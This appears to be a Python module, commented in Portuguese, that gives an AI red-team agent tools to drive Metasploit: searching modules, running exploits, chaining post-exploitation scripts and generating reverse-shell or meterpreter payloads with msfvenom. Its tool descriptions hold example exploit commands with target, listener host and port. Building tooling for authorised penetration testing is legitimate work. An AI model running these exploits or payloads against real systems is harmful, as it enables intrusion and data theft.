"""Ferramentas de operação do Metasploit Framework (não-interativo).

O agente orquestra o Metasploit de duas formas:
  - tiro único: `msfconsole -q -x "<comandos>; exit"` (msf_run / msf_search);
  - fluxo multi-passo: `msfconsole -q -r <script.rc>` (msf_resource), onde um único
    processo segura a sessão enquanto exploit -> sessão -> post-exploração rodam.

Regra de ouro (evita hallucinação de módulo): o modelo NUNCA inventa o caminho de
um módulo — usa `msf_search` PRIMEIRO e passa o caminho EXATO retornado.

A saída tem os códigos ANSI removidos e é truncada, para o modelo ler só o
conteúdo relevante.
"""

from __future__ import annotations

import os
import re
import subprocess
import tempfile
import time
from pathlib import Path
from typing import Any

from src.tools.registry import Tool, ToolRegistry

MAX_OUTPUT = 8000

# Códigos ANSI (cores/estilo) emitidos pelo msfconsole — removidos do contexto.
_ANSI_RE = re.compile(r"\x1b\[[0-9;]*[a-zA-Z]")


def _clean(text: str, max_out: int = MAX_OUTPUT) -> str:
    """Remove ANSI, normaliza retorno de carro e trunca a saída do msfconsole."""
    text = _ANSI_RE.sub("", text)
    text = text.replace("\r", "\n")
    if len(text) > max_out:
        text = text[:max_out] + f"\n...[truncado, {len(text) - max_out} chars restantes]"
    return text.strip() or "(sem saída)"


def _run_msf(commands: str, timeout: int = 300) -> str:
    """Roda msfconsole não-interativo (-x) e devolve a saída limpa."""
    cmd = ["msfconsole", "-q", "-x", commands + "; exit"]
    try:
        proc = subprocess.run(
            cmd, capture_output=True, encoding="utf-8", errors="replace", timeout=timeout
        )
    except FileNotFoundError:
        return "ERRO: comando não encontrado: msfconsole (instale o metasploit-framework)."
    except subprocess.TimeoutExpired:
        return f"ERRO: timeout ({timeout}s) executando msfconsole."
    return _clean((proc.stdout or "") + (proc.stderr or ""))


def _run_msf_resource(path: Path, timeout: int = 300) -> str:
    """Roda um resource script (.rc) e devolve a saída limpa."""
    cmd = ["msfconsole", "-q", "-r", str(path)]
    try:
        proc = subprocess.run(
            cmd, capture_output=True, encoding="utf-8", errors="replace", timeout=timeout
        )
    except FileNotFoundError:
        return "ERRO: comando não encontrado: msfconsole (instale o metasploit-framework)."
    except subprocess.TimeoutExpired:
        return f"ERRO: timeout ({timeout}s) executando msfconsole."
    return _clean((proc.stdout or "") + (proc.stderr or ""))


def msf_search_tool(args: dict[str, Any]) -> str:
    """Pesquisa módulos do Metasploit (search) e devolve a lista."""
    query = str(args.get("query", "")).strip()
    if not query:
        return "ERRO: informe a consulta (CVE, produto, técnica, etc.)."
    return _run_msf(f"search {query}", timeout=120)


def msf_run_tool(args: dict[str, Any]) -> str:
    """Executa comandos msfconsole não-interativos (use/set/run/exploit)."""
    commands = str(args.get("commands", "")).strip()
    if not commands:
        return (
            "ERRO: informe os comandos (ex.: 'use exploit/...; set RHOSTS 1.2.3.4; run')."
        )
    return _run_msf(commands)


def msf_resource_tool(args: dict[str, Any]) -> str:
    """Escreve e executa um resource script (.rc) multi-passo."""
    script = str(args.get("script", "")).strip()
    if not script:
        return "ERRO: informe o conteúdo do resource script (.rc)."
    path = Path(tempfile.gettempdir()) / f"msf_{os.getpid()}_{int(time.time())}.rc"
    try:
        path.write_text(script + "\nexit\n", encoding="utf-8")
        return _run_msf_resource(path)
    finally:
        path.unlink(missing_ok=True)


def msfvenom_gen_tool(args: dict[str, Any]) -> str:
    """Gera um payload (reverse shell/meterpreter) via msfvenom e salva em disco."""
    payload = str(args.get("payload") or "").strip()
    lhost = str(args.get("lhost") or "").strip()
    lport = str(args.get("lport") or "").strip()
    fmt = str(args.get("format") or "elf").strip()
    if not payload or not lhost or not lport:
        return "ERRO: informe 'payload', 'lhost' e 'lport'."
    outdir = Path.home() / ".redteam" / "payloads"
    outdir.mkdir(parents=True, exist_ok=True)
    outpath = outdir / f"{payload.replace('/', '_').replace(' ', '_')}.{fmt}"
    cmd = ["msfvenom", "-p", payload, f"LHOST={lhost}", f"LPORT={lport}",
           "-f", fmt, "-o", str(outpath)]
    try:
        proc = subprocess.run(cmd, capture_output=True, encoding="utf-8",
                              errors="replace", timeout=300)
    except FileNotFoundError:
        return "ERRO: comando não encontrado: msfvenom (instale o metasploit-framework)."
    except subprocess.TimeoutExpired:
        return "ERRO: timeout gerando payload com msfvenom."
    out = (proc.stdout or "") + (proc.stderr or "")
    if proc.returncode != 0:
        return f"ERRO msfvenom: {out[:MAX_OUTPUT]}"
    size = outpath.stat().st_size if outpath.exists() else 0
    return f"Payload gerado: {outpath} ({size} bytes)\n{_clean(out, 2000)}"


def build_msf_tools(registry: ToolRegistry) -> None:
    registry.register(
        Tool(
            name="msf_search",
            description=(
                "Pesquisa módulos do Metasploit Framework (search) e devolve a lista. "
                "Use SEMPRE antes de rodar um módulo, para obter o caminho EXATO do "
                "módulo (nunca invente nomes de módulo). Passe um CVE-ID "
                "(ex.: 'CVE-2024-1234'), produto+versão (ex.: 'nginx 1.18') ou termo "
                "de técnica (ex.: 'log4shell', 'smb', 'ms17-010')."
            ),
            parameters={
                "type": "object",
                "properties": {
                    "query": {
                        "type": "string",
                        "description": "CVE-ID, produto+versão ou termo de técnica a pesquisar.",
                    },
                },
                "required": ["query"],
            },
            target_arg=None,
            func=msf_search_tool,
        )
    )
    registry.register(
        Tool(
            name="msf_run",
            description=(
                "Executa comandos do msfconsole de forma NÃO-interativa (tiro único), "
                "separados por ';'. Use o caminho EXATO do módulo retornado por "
                "msf_search. Ex.: 'use exploit/multi/http/log4shell_header_injection; "
                "set RHOSTS 1.2.3.4; set LHOST 2.3.4.5; set LPORT 4444; run'. Devolve a "
                "saída do módulo (sucesso/falha). Para fluxo com sessão/pós-exploração "
                "num único processo, prefira msf_resource."
            ),
            parameters={
                "type": "object",
                "properties": {
                    "commands": {
                        "type": "string",
                        "description": "Comandos msfconsole separados por ';' (use/set/run/exploit).",
                    },
                },
                "required": ["commands"],
            },
            target_arg=None,
            host_scan_args=["commands"],
            func=msf_run_tool,
        )
    )
    registry.register(
        Tool(
            name="msf_resource",
            description=(
                "Executa um resource script (.rc) do Metasploit para fluxo MULTI-passo "
                "(exploit -> sessão -> pós-exploração) num único processo, mantendo a "
                "sessão viva enquanto o script roda. Passe o conteúdo do script (um "
                "comando por linha), ex.: 'use exploit/...\\nset RHOSTS x\\nrun\\nuse "
                "post/multi/gather/...\\nset SESSION 1\\nrun'. Use quando precisar "
                "encadear exploit + post módulos na mesma sessão."
            ),
            parameters={
                "type": "object",
                "properties": {
                    "script": {
                        "type": "string",
                        "description": "Conteúdo do resource script (.rc), um comando por linha.",
                    },
                },
                "required": ["script"],
            },
            target_arg=None,
            host_scan_args=["script"],
            func=msf_resource_tool,
        )
    )
    registry.register(
        Tool(
            name="msfvenom_gen",
            description=(
                "Gera um payload (reverse shell/meterpreter) via msfvenom e salva em "
                "~/.redteam/payloads/. Informe 'payload' (ex.: linux/x64/meterpreter/reverse_tcp, "
                "windows/x64/meterpreter/reverse_tcp), 'lhost' (seu IP) e 'lport'. 'format' "
                "opcional (elf, exe, raw, python...). Geração LOCAL de artefato para uso em "
                "engajamento AUTORIZADO — não executa nada no alvo."
            ),
            parameters={
                "type": "object",
                "properties": {
                    "payload": {"type": "string", "description": "Payload msfvenom (ex.: linux/x64/meterpreter/reverse_tcp)."},
                    "lhost": {"type": "string", "description": "IP do listener (LHOST)."},
                    "lport": {"type": "string", "description": "Porta do listener (LPORT)."},
                    "format": {"type": "string", "description": "Formato de saída (elf, exe, raw, python...)."},
                },
                "required": ["payload", "lhost", "lport"],
            },
            target_arg=None,
            func=msfvenom_gen_tool,
        )
    )
